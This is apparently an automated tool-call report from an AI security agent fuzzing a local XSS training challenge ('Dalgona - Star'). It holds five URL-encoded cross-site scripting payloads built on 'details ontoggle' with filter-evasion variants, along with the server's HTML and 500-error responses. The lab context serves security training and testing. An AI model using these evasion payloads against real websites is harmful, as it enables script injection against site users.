# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: probe_details_500_boundary_cor
- **Call ID**: 3EL3laB9QopiVskQx4y8pWakAA5

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32787
concurrent: 5
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3Cdetails%2Fopen%2Fontoggle%3Dalert(%27XSS%27)%3E
    /page?name=%3Cdetails%20open%20ontoggle%3Dalert(%27XSS%27)%3E
    /page?name=%3Cdetails%09open%09ontoggle%3Dalert(%27XSS%27)%3E
    /page?name=%3Cdetails/open/ontoggle=alert(String.fromCharCode(88,83,83))%3E
    /page?name=%3Cdetails/open/ontoggle=window%5B'alert'%5D('XSS')%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/5] /page?name=%3Cdetails%2Fopen%2Fontoggle%3Dalert(%27XSS%27)%3E -> Status: 200, Size: 918 bytes
[info] [3/5] /page?name=%3Cdetails%09open%09ontoggle%3Dalert(%27XSS%27)%3E -> Status: 200, Size: 918 bytes
[info] [5/5] /page?name=%3Cdetails/open/ontoggle=window%5B'alert'%5D('XSS')%3E -> Status: 200, Size: 918 bytes
[info] [4/5] /page?name=%3Cdetails/open/ontoggle=alert(String.fromCharCode(88,83,83))%3E -> Status: 200, Size: 918 bytes
[info] [2/5] /page?name=%3Cdetails%20open%20ontoggle%3Dalert(%27XSS%27)%3E -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4285028410.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%3Cdetails%2Fopen%2Fontoggle%3Dalert(%27XSS%27)%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:56:13 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Cdetails%09open%09ontoggle%3Dalert(%27XSS%27)%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:56:13 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%3Cdetails/open/ontoggle=window%5B'alert'%5D('XSS')%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:56:13 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%3Cdetails/open/ontoggle=alert(String.fromCharCode(88,83,83))%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:56:13 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3Cdetails%20open%20ontoggle%3Dalert(%27XSS%27)%3E
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:56:13 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%3Cdetails%2Fopen%2Fontoggle%3Dale...   200      918       
[info] 3      /page?name=%3Cdetails%09open%09ontoggle%3Dale...   200      918       
[info] 5      /page?name=%3Cdetails/open/ontoggle=window%5B...   200      918       
[info] 4      /page?name=%3Cdetails/open/ontoggle=alert(Str...   200      918       
[info] 2      /page?name=%3Cdetails%20open%20ontoggle%3Dale...   500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
